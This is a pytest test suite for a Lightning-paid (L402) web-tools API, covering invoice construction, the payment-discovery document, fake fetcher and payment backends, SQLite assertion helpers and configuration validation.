"""Pytest suite for the L402 Web Tools API.

Run from the project root:  python -m pytest -q
"""

from __future__ import annotations

import ast
import asyncio
import copy
import gzip
import importlib.util
import sys
import urllib.error
import urllib.parse
import urllib.request
from concurrent.futures import ThreadPoolExecutor
import hashlib
import json
import logging
import re
import socket
import ssl
import time
import uuid
import zlib
from datetime import datetime, timedelta, timezone
from pathlib import Path
from types import SimpleNamespace
from typing import Any

import httpx
import pytest
from cryptography import x509
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.x509.oid import NameOID
from fastapi.testclient import TestClient
from pydantic import SecretStr, ValidationError
from pymacaroons import Macaroon

import app.l402 as l402_module
import app.lightning as lightning_module
import app.markdown_service as markdown_module
import mcp_server
from app.bolt11 import decode_bolt11_amount_sats, encode_bolt11, verify_bech32
from app.catalog import (
    ENDPOINTS,
    ENDPOINTS_BY_PATH,
    HERO_TOPUP_SATS,
    SERVICE_TAGLINE,
    TOPUP_AMOUNTS,
    TOPUP_PATH,
    topup_credited_sats,
    topup_hero_bundle,
)
from app.config import Settings
from app.dns_ssl_service import (
    DnsQueryResult,
    DnsSslAuditor,
    _inspect_tls_endpoint,
    analyze_certificate,
    analyze_dmarc,
    analyze_spf,
    hostname_matches,
    probe_tls,
    validate_domain,
)
from app.errors import (

    ContentExtractionError,
    FetchError,
    HostResolutionError,
    InvalidDomainError,
    InvalidURLError,
    LightningError,
    LightningTimeoutError,
    RenderError,
    RenderUnavailableError,
    SSRFBlockedError,
    StateStoreError,
    TooManyRedirectsError,
    UnsupportedContentTypeError,
    UpstreamTimeoutError,
    UpstreamTooLargeError,
)
from app.http_guards import get_client_ip, normalize_client_ip
from app.l402 import L402Service
from app.lightning import (
    AlbyNwcBackend,
    DemoBackend,
    Invoice,
    LnbitsBackend,
    PaymentStatus,
    create_lightning_backend,
)
from app.main import create_app
from app.markdown_service import count_words, extract_clean_markdown
from app.metadata_service import extract_metadata
from app.models import DnsSslReport
import sqlite3

from app.render_service import (
    BrowserRequestGuard,
    PlaywrightRenderer,
    RenderedPage,
    SafeBrowserProxy,
    extract_structured_data,
)
from app.revenue import SatsEurConverter, SatsUsdConverter, StateStore, build_revenue_report, sats_to_eur, sats_to_usd
from app.search_service import (
    SearchHit,
    WebSearchService,
    parse_html_results,
    parse_lite_results,
    resolve_result_url,
)
from app.renderer import ScreenshotResult
from app.security import (
    BinaryResponse,
    FetchedPage,
    PinnedNetworkBackend,
    RawResponse,
    SafeFetcher,
    SafeResolver,
    _decode_html,
    _decompress_body,
    is_ip_blocked,
    parse_and_validate_url,
)

PROJECT_ROOT = Path(__file__).resolve().parent
PUBLIC_BASE = "https://api.example.test"
TEST_PREIMAGE = "0123456789abcdef" * 4
OTHER_PREIMAGE = "fedcba9876543210" * 4
TEST_SECRET = "3f9a1c7e5b2d4f6a8c0e1d3b5a7c9e2f4d6b8a0c1e3f5a7b9d1c3e5f7a9b0d2c"
TEST_PAYMENT_HASH = hashlib.sha256(bytes.fromhex(TEST_PREIMAGE)).hexdigest()
UNAUTHORIZED_BODY = {"error": "unauthorized", "message": "Invalid or expired L402 credentials."}

PAYMENT_DISCOVERY_PATHS = ("/.well-known/x402", "/.well-known/x402.json", "/.well-known/l402.json")
PAYMENT_DISCOVERY_SECURITY_HEADERS = {
    "x-content-type-options": "nosniff",
    "x-frame-options": "DENY",
    "referrer-policy": "no-referrer",
    "permissions-policy": "camera=(), microphone=(), geolocation=()",
}


def _expected_discovery_links() -> dict[str, str]:
    return {
        "llms_txt": f"{PUBLIC_BASE}/llms.txt",
        "llms_full_txt": f"{PUBLIC_BASE}/llms-full.txt",
        "openapi": f"{PUBLIC_BASE}/openapi.json",
        "ai_plugin": f"{PUBLIC_BASE}/.well-known/ai-plugin.json",
        "mcp_manifest": f"{PUBLIC_BASE}/.well-known/mcp.json",
        "server_card": f"{PUBLIC_BASE}/.well-known/mcp/server-card.json",
        "agent_card": f"{PUBLIC_BASE}/.well-known/agent.json",
        "pricing": f"{PUBLIC_BASE}/pricing",
        "l402_discovery": f"{PUBLIC_BASE}/.well-known/l402.json",
        "x402_discovery": f"{PUBLIC_BASE}/.well-known/x402",
        "contract": f"{PUBLIC_BASE}/.well-known/satfetch-contract.json",
        "changelog": f"{PUBLIC_BASE}/changelog",
        "topup_page": f"{PUBLIC_BASE}/topup",
        "playground_page": f"{PUBLIC_BASE}/playground",
        "about": f"{PUBLIC_BASE}/about",
        "economics": f"{PUBLIC_BASE}/economics",
        "terms": f"{PUBLIC_BASE}/terms",
        "privacy": f"{PUBLIC_BASE}/privacy",
        "legal": f"{PUBLIC_BASE}/legal",
        "contact": f"{PUBLIC_BASE}/contact",
        "sitemap": f"{PUBLIC_BASE}/sitemap.xml",
        "app": f"{PUBLIC_BASE}/app",
        "health": f"{PUBLIC_BASE}/healthz",
        "sdk_python": f"{PUBLIC_BASE}/sdk/satfetch.py",
        "sdk_typescript": f"{PUBLIC_BASE}/sdk/satfetch.ts",
        "proofs": f"{PUBLIC_BASE}/proofs",
        "proofs_page": f"{PUBLIC_BASE}/proofs",
    }


def make_bolt11(
    hrp_amount: str,
    *,
    prefix: str = "lnbc",
    words: int = 40,
    payment_hash: str | None = None,
    timestamp: int | None = None,
    expiry_seconds: int = 3600,
) -> str:
    """Build a checksummed BOLT-11 test invoice with valid payment_hash and expiry tags."""
    stamp = int(time.time()) if timestamp is None else int(timestamp)
    digest = payment_hash or hashlib.sha256(f"{prefix}{hrp_amount}:{words}".encode()).hexdigest()
    payload: list[int] = [((stamp >> (5 * (6 - index))) & 31) for index in range(7)]
    hash_value = int(digest, 16) << 4
    payload.extend([1, (52 >> 5) & 31, 52 & 31])
    payload.extend([(hash_value >> (5 * shift)) & 31 for shift in range(51, -1, -1)])
    expiry_words: list[int] = []
    remaining = max(0, int(expiry_seconds))
    if remaining == 0:
        expiry_words = [0]
    while remaining:
        expiry_words.append(remaining & 31)
        remaining >>= 5
    expiry_words.reverse()
    payload.extend([6, (len(expiry_words) >> 5) & 31, len(expiry_words) & 31])
    payload.extend(expiry_words)
    if words > len(payload):
        payload.extend([((index * 7 + 3) % 32) for index in range(words - len(payload))])
    # BOLT-11 ends with a 104-word (520-bit) recoverable ECDSA signature. Test
    # invoices carry a deterministic non-zero placeholder so parsers enforce the
    # real wire layout and reject unsigned payloads.
    payload.extend([((index * 11 + 7) % 31) + 1 for index in range(104)])
    return encode_bolt11(f"{prefix}{hrp_amount}", payload)


def _assert_invoice_expiry(settings: Settings) -> None:
    assert settings.invoice_expiry_seconds == 300


INVOICE_ZERO = make_bolt11("")
INVOICE_FRACTIONAL = make_bolt11("15p")
INVOICE_5 = make_bolt11("50n")
INVOICE_10 = make_bolt11("100n")
INVOICE_14 = make_bolt11("140n")
INVOICE_15 = make_bolt11("150n")
INVOICE_50000 = make_bolt11("500000n")


def _assert_payment_discovery_document(
    data: dict[str, Any],
    settings: Settings,
    *,
    rate: float,
    source: str,
) -> None:
    assert set(data) == {
        "schema_version",
        "name",
        "version",
        "description",
        "base_url",
        "currency",
        "btc_eur_rate",
        "btc_eur_rate_source",
        "btc_eur_cache_seconds",
        "btc_usd_rate",
        "btc_usd_source",
        "btc_usd_cache_seconds",
        "recommended_topup_usd",
        "demo_mode",
        "payment",
        "free_tier",
        "prepaid_topup",
        "receipts",
        "topup_hint",
        "endpoints",
        "discovery",
        "strongest_tools",
        "free_routes",
        "app_page",
        "bounty",
        "x402",
        "payment_rails",
        "proofs_page",
        "proof_explorer",
        "workflow",
        "table_extract",
    }
    assert data["schema_version"] == "1.0"
    hint = data["topup_hint"]
    assert hint["endpoint"] == f"{PUBLIC_BASE}/v1/topup"
    assert hint["page"] == f"{PUBLIC_BASE}/topup"
    assert "5,000 sats" in hint["message"]
    assert (data["name"], data["version"], data["description"]) == (
        settings.app_name,
        settings.api_version,
        SERVICE_TAGLINE,
    )
    assert data["base_url"] == PUBLIC_BASE
    assert data["currency"] == "sat"
    assert data["btc_eur_rate"] == rate
    assert data["btc_eur_rate_source"] == source
    assert data["btc_eur_cache_seconds"] == settings.btc_eur_cache_seconds
    assert data["btc_usd_rate"] == settings.fallback_btc_usd_rate
    assert data["btc_usd_source"] == "fallback"
    assert data["btc_usd_cache_seconds"] == settings.btc_eur_cache_seconds
    assert data["recommended_topup_usd"] == pytest.approx(
        round(sats_to_usd(HERO_TOPUP_SATS, settings.fallback_btc_usd_rate), 8)
    )
    assert data["demo_mode"] is settings.demo_mode
    assert "demo_preimage" not in json.dumps(data)
    payment = data["payment"]
    assert set(payment) == {
        "protocol",
        "payment_method",
        "http_status",
        "invoice_format",
        "challenge",
        "authorization",
        "single_use",
        "fair_billing",
        "invoice_expiry_seconds",
    }
    assert payment["protocol"] == "L402"
    assert payment["payment_method"] == "Bitcoin Lightning"
    assert payment["http_status"] == 402
    assert payment["invoice_format"] == "BOLT-11"
    assert payment["challenge"] == {
        "header": "WWW-Authenticate",
        "format": 'L402 macaroon="...", invoice="..."',
        "json_fields": [
            "macaroon",
            "invoice",
            "payment_hash",
            "price_sats",
            "expires_at",
            "instructions",
        ],
    }
    assert payment["authorization"] == {
        "header": "Authorization",
        "format": "L402 <macaroon>:<preimage>",
    }
    assert payment["single_use"] is True
    assert payment["fair_billing"] is True
    assert payment["invoice_expiry_seconds"] == settings.invoice_expiry_seconds
    assert data["free_tier"] == {
        "calls_per_window": settings.free_calls_per_window,
        "render_calls_per_window": 0,
        "global_daily_limit": settings.free_global_daily_limit,
        "web_search_daily_limit": settings.free_web_search_daily_limit,
        "per_domain_hourly_limit": settings.free_domain_hourly_limit,
        "window_seconds": settings.free_tier_window_seconds,
        "scope": "per client network (IPv4 /24, IPv6 /48)",
        "header_remaining": "X-Free-Calls-Remaining",
        "header_limit": "X-Free-Calls-Limit",
        "header_reset": "X-Free-Calls-Reset",
        "header_topup_hint": "X-L402-Topup-Hint",
    }
    prepaid = data["prepaid_topup"]
    assert set(prepaid) == {
        "endpoint",
        "method",
        "amounts_sats",
        "recommended_sats",
        "hero_bundle",
        "topup_page",
        "tiers",
        "balance_header",
        "multi_use",
        "macaroon_expiry_seconds",
        "invoice_expiry_seconds",
        "expiry_policy",
        "fiat_disclaimer",
        "bundles",
        "description",
    }
    assert prepaid["endpoint"] == f"{PUBLIC_BASE}{TOPUP_PATH}"
    assert prepaid["method"] == "POST"
    assert prepaid["amounts_sats"] == list(TOPUP_AMOUNTS)
    assert prepaid["amounts_sats"] == [5000, 500, 100]
    assert prepaid["recommended_sats"] == HERO_TOPUP_SATS == 5000
    assert prepaid["hero_bundle"] == topup_hero_bundle()
    assert prepaid["topup_page"] == f"{PUBLIC_BASE}/topup"
    assert prepaid["balance_header"] == "X-L402-Balance-Remaining"
    assert prepaid["multi_use"] is True
    assert prepaid["macaroon_expiry_seconds"] == settings.prepaid_macaroon_expiry_seconds
    assert prepaid["invoice_expiry_seconds"] == settings.invoice_expiry_seconds
    assert isinstance(prepaid["description"], str) and prepaid["description"]
    assert [tier["amount_sats"] for tier in prepaid["tiers"]] == list(TOPUP_AMOUNTS)
    for tier in prepaid["tiers"]:
        assert set(tier) == {"amount_sats", "estimated_eur", "estimated_usd", "bonus_percent", "bonus_sats", "credited_sats", "label"}
        assert tier["estimated_eur"] == pytest.approx(round(sats_to_eur(tier["amount_sats"], rate), 8))
        assert tier["estimated_usd"] == pytest.approx(
            round(sats_to_usd(tier["amount_sats"], settings.fallback_btc_usd_rate), 8)
        )
    assert len(data["endpoints"]) == len(ENDPOINTS)
    for entry, spec in zip(data["endpoints"], ENDPOINTS):
        assert set(entry) == {"method", "path", "endpoint", "id", "name", "price_sats", "estimated_eur", "price_usd", "description"}
        assert entry["method"] == spec.method
        assert entry["path"] == spec.path
        assert entry["endpoint"] == f"{PUBLIC_BASE}{spec.path}"
        assert entry["id"] == spec.id
        assert entry["name"] == spec.name
        assert entry["price_sats"] == spec.price_sats
        assert entry["description"] == spec.description
        assert entry["estimated_eur"] == pytest.approx(round(sats_to_eur(spec.price_sats, rate), 8))
        assert entry["price_usd"] == pytest.approx(round(sats_to_usd(spec.price_sats, settings.fallback_btc_usd_rate), 8))
    receipts = data["receipts"]
    assert receipts["header"] == "X-L402-Receipt"
    assert receipts["format"] == "<base64url(payload)>.<base64url(hmac-sha256)>"
    assert receipts["algorithm"] == "HMAC-SHA256"
    assert receipts["payload_fields"] == [
        "v",
        "receipt_id",
        "endpoint",
        "target_sha256",
        "response_sha256",
        "sats_charged",
        "ts",
        "kid",
    ]
    assert receipts["verify"] == {
        "method": "POST",
        "url": f"{PUBLIC_BASE}/v1/verify-receipt",
        "body": {"receipt": "<token>", "response_sha256": "<optional 64-hex>"},
        "free": True,
    }
    assert data["discovery"] == _expected_discovery_links()


# ---------------------------------------------------------------------------
# Fixtures and helpers
# ---------------------------------------------------------------------------


@pytest.fixture(autouse=True)
def _isolate_app_environment(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    """Keep tests independent from a local .env file.

    Importing mcp_server calls load_dotenv(), so a developer .env (for example a
    production configuration) would otherwise override the test settings.
    """
    for field_name in Settings.model_fields:
        monkeypatch.delenv(field_name.upper(), raising=False)
    for name in (
        "L402_API_BASE_URL",
        "L402_MCP_NWC_URL",
        "L402_MCP_MAX_PRICE_SATS",
        "L402_MCP_MAX_SESSION_SATS",
        "L402_MCP_DEMO_PREIMAGE",
        "L402_PREPAID_TOKEN",
        "L402_MACAROON",
        "L402_MCP_AUTHORIZATION",
        "L402_MCP_NETWORK",
        "L402_MCP_STATE_FILE",
        "L402_MCP_RESET_BLOCK",
        "NOSTR_DVM_NSEC",
        "NOSTR_DVM_RELAYS",
    ):
        monkeypatch.delenv(name, raising=False)
    monkeypatch.setenv("L402_MCP_STATE_FILE", str(tmp_path / "mcp_session.json"))


def macaroon_payment_id(macaroon_or_challenge: str | dict[str, Any]) -> str:
    """Return the payment_id embedded in an L402 macaroon or a 402 challenge body."""
    token = macaroon_or_challenge["macaroon"] if isinstance(macaroon_or_challenge, dict) else macaroon_or_challenge
    identifier = Macaroon.deserialize(token).identifier
    if isinstance(identifier, bytes):
        identifier = identifier.decode("utf-8")
    return identifier.split(":", 1)[1]


def prepaid_session(client: TestClient, amount_sats: int = 100) -> tuple[dict[str, Any], str]:
    """Create a top-up challenge, activate it, and return (challenge, payment_id)."""
    challenge = request_challenge(client, "/v1/topup", {"amount_sats": amount_sats})
    activated = client.post("/v1/topup", json={"amount_sats": amount_sats}, headers=auth_headers(challenge))
    assert activated.status_code == 200, activated.text
    return challenge, macaroon_payment_id(challenge)


def make_settings(tmp_path: Path, **overrides: Any) -> Settings:
    values: dict[str, Any] = {
        "_env_file": None,
        "public_base_url": PUBLIC_BASE,
        "demo_mode": True,
        "demo_preimage": SecretStr(TEST_PREIMAGE),
        "l402_secret_key": SecretStr(TEST_SECRET),
        "state_db_path": tmp_path / "api_state.db",
        "revenue_goal_eur": 15.0,
        "fallback_btc_eur_rate": 75_000.0,
        "free_calls_per_window": 0,
        "free_tier_window_seconds": 86_400,
        "rate_limit_requests": 1000,
        "rate_limit_window_seconds": 60,
        "trust_proxy_headers": False,
        # Tests pin the HTML backend explicitly; production defaults to duckduckgo_lite.
        "search_backend": "duckduckgo_html",
    }
    values.update(overrides)
    return Settings(**values)


def make_prod_settings(tmp_path: Path, **overrides: Any) -> Settings:
    values: dict[str, Any] = {
        "demo_mode": False,
        "lightning_provider": "lnbits",
        "lnbits_url": "https://lnbits.example.test",
        "lnbits_invoice_key": SecretStr("9f4c2a7e1b8d6053c9a7e2f4b6d80135"),
        "renderer_internal_token": SecretStr("9c1f7a42e6b8d305f4a2c9e17b6d8043a5f1e9c27b4d6083"),
    }
    values.update(overrides)
    return make_settings(tmp_path, **values)


def make_free_settings(tmp_path: Path, **overrides: Any) -> Settings:
    """Settings with the production free tier enabled (5 calls per 24 hours).

    Legacy flow tests disable the per-domain cap so repeated calls to one fixture URL
    reach the per-IP limit; dedicated tests set free_domain_hourly_limit=3.
    """
    values: dict[str, Any] = {"free_calls_per_window": 5, "free_domain_hourly_limit": 0}
    values.update(overrides)
    return make_settings(tmp_path, **values)


def offline_converter(settings: Settings, *, rate: float | None = None) -> SatsEurConverter:
    """EUR converter with no network tickers: fixed rate, no outbound calls."""
    return SatsEurConverter(rate if rate is not None else settings.fallback_btc_eur_rate, tickers=())


def make_app(settings: Settings, **kwargs: Any):
    """create_app with offline EUR and USD converters unless a test injects its own."""
    kwargs.setdefault("eur_converter", offline_converter(settings))
    kwargs.setdefault(
        "usd_converter",
        SatsUsdConverter(settings.fallback_btc_usd_rate, tickers=()),
    )
    if settings.demo_mode:
        return create_app(settings, **kwargs)
    import tempfile

    from app import integrity
    from app import main as main_module

    project_root = Path(__file__).resolve().parent
    original_verify = main_module.verify_integrity
    with tempfile.TemporaryDirectory() as tmp_dir:
        manifest_path = Path(tmp_dir) / integrity.MANIFEST_FILENAME
        integrity.generate_manifest(
            root=project_root,
            manifest_path=manifest_path,
            secret=settings.resolved_integrity_secret,
        )

        def _verify_for_test(secret=None, enforce=True, **verify_kwargs):
            return original_verify(
                root=project_root,
                manifest_path=manifest_path,
                secret=secret,
                enforce=enforce,
                **verify_kwargs,
            )

        main_module.verify_integrity = _verify_for_test
        try:
            return create_app(settings, **kwargs)
        finally:
            main_module.verify_integrity = original_verify


SAMPLE_ARTICLE_HTML = """<!doctype html>
<html lang="nl">
<head>
  <title>Paginatitel - Voorbeeldsite</title>
  <meta name="description" content="Een voorbeeldartikel.">
  <style>.ad { display: block; }</style>
  <script>window.tracking = "console.log('tracker')";</script>
</head>
<body>
  <header class="site-header"><nav><a href="/">Home</a><a href="/over-ons">Over ons</a></nav></header>
  <div class="cookie-banner">Wij gebruiken cookies. <button>Accepteer alles</button></div>
  <main>
    <article>
      <h1>Grote kop</h1>
      <p>Dit is de eerste paragraaf met <strong>belangrijke</strong> informatie en een <a href="https://example.org/meer">link naar meer</a>. Nog wat extra tekst om het artikel inhoud te geven.</p>
      <div class="ad-slot">KOOP NU! Dit is een advertentie.</div>
      <h2>Subkop</h2>
      <p>Tweede paragraaf met meer uitleg over het onderwerp. Hier staat ook een opsomming:</p>
      <ul><li>Eerste punt</li><li>Tweede punt</li></ul>
      <p>Derde paragraaf met nog meer tekst. De kwaliteit van de extractie is belangrijk voor LLMs.</p>
      <aside class="related">Gerelateerde artikelen: foo bar</aside>
    </article>
  </main>
  <footer><p>Copyright 2026 Voorbeeldsite</p></footer>
  <script>console.log('tracker')</script>
</body>
</html>
"""

METADATA_HTML = """<!doctype html>
<html lang="nl-BE">
<head>
  <title>Meta Titel</title>
  <meta property="og:title" content="OG Titel">
  <meta property="og:image" content="https://cdn.example.com/a.jpg">
  <meta property="og:image" content="https://cdn.example.com/b.jpg">
  <meta name="og:description" content="Een beschrijving">
  <meta property="article:published_time" content="2026-01-02T03:04:05Z">
  <meta property="twitter:card" content="summary">
  <link rel="canonical" href="/canonical-page">
  <script type="application/ld+json">{"@context":"https://schema.org","@type":"Article","headline":"Hoi"}</script>
  <script type="application/ld+json">[{"@type":"Organization","name":"Voorbeeld"},{"@type":"WebSite","name":"Site"}]</script>
  <script type="application/ld+json">{dit is geen json</script>
</head>
<body>
  <a href="/intern">Intern</a>
  <a href="https://www.example.com/blog/post">Zelfde site met www</a>
  <a href="https://other.org/path?x=1#frag">Externe <span>link</span></a>
  <a href="//cdn.other.net/lib.js" rel="nofollow noopener">CDN</a>
  <a href="mailto:iemand@example.com">Mail</a>
  <a href="javascript:void(0)">JS</a>
  <a href="https://other.org/path?x=1#frag">Nog eens extern</a>
</body>
</html>
"""


def make_tls_dict(**overrides: Any) -> dict[str, Any]:
    base: dict[str, Any] = {
        "checked": True,
        "hostname": "example.com",
        "ip": "93.184.216.34",
        "port": 443,
        "valid": True,
        "trusted_chain": True,
        "hostname_matches": True,
        "issuer": "DigiCert Inc",
        "issuer_dn": {"common_name": "DigiCert TLS RSA SHA256 2020 CA1", "organization": "DigiCert Inc", "country": "US"},
        "subject": {"common_name": "example.com"},
        "subject_alt_names": ["example.com", "www.example.com"],
        "valid_from": "2026-01-01T00:00:00Z",
        "valid_to": "2027-01-01T00:00:00Z",
        "days_remaining": 120,
        "validity_days": 365,
        "expired": False,
        "not_yet_valid": False,
        "tls_version": "TLSv1.3",
        "cipher": "TLS_AES_256_GCM_SHA384",
        "error": None,
    }
    base.update(overrides)
    return base


def make_dns_report() -> dict[str, Any]:
    return {
        "domain": "example.com",
        "ascii_domain": "example.com",
        "audited_at": "2026-12-19T00:00:00Z",
        "dns": {
            "A": {"records": ["93.184.216.34"], "status": "ok", "error": None},
            "AAAA": {"records": ["2606:2800:220:1:248:1893:25c8:1946"], "status": "ok", "error": None},
            "MX": {"records": [{"priority": 10, "exchange": "mail.example.com"}], "status": "ok", "error": None},
            "TXT": {"records": ["v=spf1 -all"], "status": "ok", "error": None},
            "SPF": {
                "found": True,
                "record": "v=spf1 -all",
                "valid": True,
                "all": "-all",
                "dns_lookups_estimated": 0,
                "issues": [],
            },
            "DMARC": {
                "found": True,
                "record": "v=DMARC1; p=reject; pct=100",
                "valid": True,
                "policy": "reject",
                "subdomain_policy": None,
                "percentage": 100,
                "rua": [],
                "ruf": [],
                "alignment": {"dkim": "r", "spf": "r"},
                "issues": [],
                "query_name": "_dmarc.example.com",
                "query_status": "ok",
            },
        },
        "tls": make_tls_dict(),
        "findings": [],
        "findings_summary": {"critical": 0, "high": 0, "medium": 0, "low": 0, "info": 0},
        "score": 100,
    }


class FakeFetcher:
    def __init__(
        self,
        *,
        html: str | None = None,
        page: FetchedPage | None = None,
        error: Exception | None = None,
        headers: dict[str, str] | None = None,
        binary: bytes | None = None,
        binary_content_type: str = "application/pdf",
        final_url: str | None = None,
    ) -> None:
        self._html = html if html is not None else SAMPLE_ARTICLE_HTML
        self._page = page
        self.error = error
        self.headers = dict(headers or {})
        self.binary = binary
        self.binary_content_type = binary_content_type
        self.final_url = final_url
        self.calls: list[dict[str, Any]] = []
        self.binary_calls: list[dict[str, Any]] = []
        self.closed = False

    async def fetch(self, url: str, *, require_html: bool = True) -> FetchedPage:
        self.calls.append({"url": url, "require_html": require_html})
        if self.error is not None:
            raise self.error
        if self._page is not None:
            page = self._page
            return FetchedPage(
                requested_url=url,
                url=page.url,
                status_code=page.status_code,
                content_type=page.content_type,
                text=page.text,
                size_bytes=page.size_bytes,
                headers=dict(page.headers) if page.headers else dict(self.headers),
            )
        return FetchedPage(
            requested_url=url,
            url=self.final_url or url,
            status_code=200,
            content_type="text/html",
            text=self._html,
            size_bytes=len(self._html.encode("utf-8")),
            headers=dict(self.headers),
        )

    async def fetch_binary(
        self,
        url: str,
        *,
        max_bytes: int = 5_000_000,
        allowed_media_types: tuple[str, ...] = ("application/pdf",),
        timeout_seconds: float = 30.0,
    ) -> BinaryResponse:
        self.binary_calls.append(
            {
                "url": url,
                "max_bytes": max_bytes,
                "allowed_media_types": allowed_media_types,
                "timeout_seconds": timeout_seconds,
            }
        )
        if self.error is not None:
            raise self.error
        body = self.binary if self.binary is not None else b""
        if len(body) > max_bytes:
            raise FetchError("The upstream response is larger than the allowed limit.")
        content_type = self.binary_content_type
        if allowed_media_types and content_type not in allowed_media_types:
            raise UnsupportedContentTypeError("The upstream server returned an unsupported content type.")
        return BinaryResponse(
            requested_url=url,
            final_url=self.final_url or url,
            status_code=200,
            content_type=content_type,
            headers={"content-type": content_type, **self.headers},
            body=body,
            size_bytes=len(body),
        )

    async def close(self) -> None:
        self.closed = True


class FakeAuditor:
    def __init__(self, report: dict[str, Any] | None = None, error: Exception | None = None) -> None:
        self.report = report or make_dns_report()
        self.error = error
        self.calls: list[str] = []
        self.closed = False

    async def audit(self, domain: str) -> dict[str, Any]:
        self.calls.append(domain)
        if self.error is not None:
            raise self.error
        return copy.deepcopy(self.report)

    async def close(self) -> None:
        self.closed = True


class FakeLightningBackend:
    provider_name = "fake"

    def __init__(self, preimage: str = TEST_PREIMAGE, paid: bool = True) -> None:
        self.preimage = preimage
        self.payment_hash = hashlib.sha256(bytes.fromhex(preimage)).hexdigest()
        self.paid = paid
        self.status_preimage: str | None = preimage
        self.invoices: list[dict[str, Any]] = []
        self.status_calls = 0
        self.fail_create = False
        self.fail_status = False
        self.closed = False

    async def create_invoice(self, *, amount_sats: int, memo: str, expiry_seconds: int) -> Invoice:
        if self.fail_create:
            raise LightningError("invoice creation failed")
        self.invoices.append({"amount_sats": amount_sats, "memo": memo, "expiry_seconds": expiry_seconds})
        return Invoice(payment_hash=self.payment_hash, invoice="lnbc10fakeinvoice")

    async def get_payment_status(self, payment_hash: str) -> PaymentStatus:
        self.status_calls += 1
        if self.fail_status:
            raise LightningError("status lookup failed")
        if payment_hash != self.payment_hash:
            return PaymentStatus(paid=False)
        return PaymentStatus(paid=self.paid, preimage=self.status_preimage if self.paid else None)

    async def close(self) -> None:
        self.closed = True


def auth_headers(challenge: dict[str, Any], preimage: str | None = None) -> dict[str, str]:
    return {"Authorization": f"L402 {challenge['macaroon']}:{preimage or challenge['demo_preimage']}"}


def request_challenge(client: TestClient, path: str, payload: dict[str, Any]) -> dict[str, Any]:
    response = client.post(path, json=payload)
    assert response.status_code == 402, response.text
    data = response.json()
    assert response.headers["www-authenticate"].startswith('L402 macaroon="')
    return data


def paid_post(
    client: TestClient,
    path: str,
    payload: dict[str, Any],
    *,
    preimage: str | None = None,
) -> httpx.Response:
    challenge = request_challenge(client, path, payload)
    return client.post(path, json=payload, headers=auth_headers(challenge, preimage))


EPHEMERAL_TABLES = {
    "rate_limits",
    "free_calls",
    "metric_events",
    "daily_metrics",
    "fingerprint_cooldowns",
    "invalid_requests",
    "upstream_failures",
    "topup_status_cache",
    "topup_locks",
}


def _db_for_sql(tmp_path: Path, sql: str) -> Path:
    if any(table in sql for table in EPHEMERAL_TABLES):
        return tmp_path / "ephemeral.db"
    return tmp_path / "api_state.db"


def db_rows(tmp_path: Path, sql: str, params: tuple[Any, ...] = ()) -> list[dict[str, Any]]:
    """Read rows straight from the SQLite state or ephemeral database for assertions."""
    conn = sqlite3.connect(str(_db_for_sql(tmp_path, sql)))
    conn.row_factory = sqlite3.Row
    try:
        return [dict(row) for row in conn.execute(sql, params).fetchall()]
    finally:
        conn.close()


def clear_invalid_requests(tmp_path: Path) -> None:
    """Reset the schema-fuzzing cooldown counter between unrelated test assertions."""
    ephemeral = tmp_path / "ephemeral.db"
    if not ephemeral.exists():
        return
    conn = sqlite3.connect(str(ephemeral))
    try:
        conn.execute("DELETE FROM invalid_requests")
        conn.commit()
    finally:
        conn.close()


def db_dump(tmp_path: Path) -> str:
    """Concatenate every row of every user table as text for secret-leak assertions."""
    chunks: list[str] = []
    for name in ("api_state.db", "ephemeral.db"):
        path = tmp_path / name
        if not path.exists():
            continue
        conn = sqlite3.connect(str(path))
        try:
            tables = [row[0] for row in conn.execute("SELECT name FROM sqlite_master WHERE type = 'table'").fetchall()]
            for table in tables:
                for row in conn.execute(f"SELECT * FROM {table}").fetchall():
                    chunks.append(" ".join(str(value) for value in row))
        finally:
            conn.close()
    return "\n".join(chunks)


# ---------------------------------------------------------------------------
# Configuration
# ---------------------------------------------------------------------------


def test_env_example_is_valid_demo_configuration() -> None:
    env_example = (PROJECT_ROOT / ".env.example").read_text(encoding="utf-8")
    assert "DEMO_MODE=false" in env_example
    # The template ships fail-closed: live mode rejects the placeholder key.
    with pytest.raises(ValidationError):
        Settings(_env_file=str(PROJECT_ROOT / ".env.example"))
    settings = Settings(_env_file=str(PROJECT_ROOT / ".env.example"), demo_mode=True)
    assert settings.demo_mode is True
    assert settings.public_base_url == "https://satsforge.tail55ceab.ts.net"
    assert settings.revenue_goal_eur == 15.0
    assert settings.fallback_btc_eur_rate == 75_000.0
    assert settings.btc_eur_cache_seconds == 900
    assert settings.render_wait_until == "networkidle"
    assert settings.search_backend == "auto"
    assert settings.state_db_path == Path("data/api_state.db")
    assert settings.trust_proxy_headers is False
    assert settings.demo_preimage.get_secret_value() == TEST_PREIMAGE
    assert settings.lnbits_invoice_key.get_secret_value().startswith("fake-")
    assert settings.nwc_timeout_seconds == 10.0
    assert settings.render_max_session_bytes == 15_000_000
    assert settings.render_max_concurrency == 2
    assert settings.render_max_uses == 25
    assert settings.brave_search_api_key.get_secret_value() == ""
    assert settings.tavily_api_key.get_secret_value() == ""


def test_public_base_url_is_normalized_and_validated(tmp_path: Path) -> None:
    settings = make_settings(tmp_path, public_base_url="HTTPS://API.Example.Test/")
    assert settings.public_base_url == "https://api.example.test"
    for bad in ("ftp://example.com", "https://example.com/api", "https://example.com?x=1", "https://user:pw@example.com", "not-a-url"):
        with pytest.raises(ValidationError):
            make_settings(tmp_path, public_base_url=bad)


def test_production_settings_reject_placeholder_secrets_and_missing_wallet_config(tmp_path: Path) -> None:
    with pytest.raises(ValidationError):
        make_settings(tmp_path, demo_mode=False)  # default secret is a placeholder
    with pytest.raises(ValidationError):
        make_settings(tmp_path, demo_mode=False, l402_secret_key=SecretStr("replace-with-a-random-secret-0000000000000000000000000000"))
    with pytest.raises(ValidationError):
        make_settings(tmp_path, demo_mode=False, lnbits_url="", lnbits_invoice_key=SecretStr(""))
    with pytest.raises(ValidationError):
        make_settings(tmp_path, demo_mode=False, lnbits_invoice_key=SecretStr(""))
    with pytest.raises(ValidationError):
        make_settings(
            tmp_path,
            demo_mode=False,
            lightning_provider="alby_nwc",
            alby_nwc_url=SecretStr("https://not-nwc.example"),
        )
    with pytest.raises(ValidationError):
        make_settings(tmp_path, demo_preimage=SecretStr("abc"))
    with pytest.raises(ValidationError):
        make_settings(tmp_path, max_payload_bytes=1_048_577)


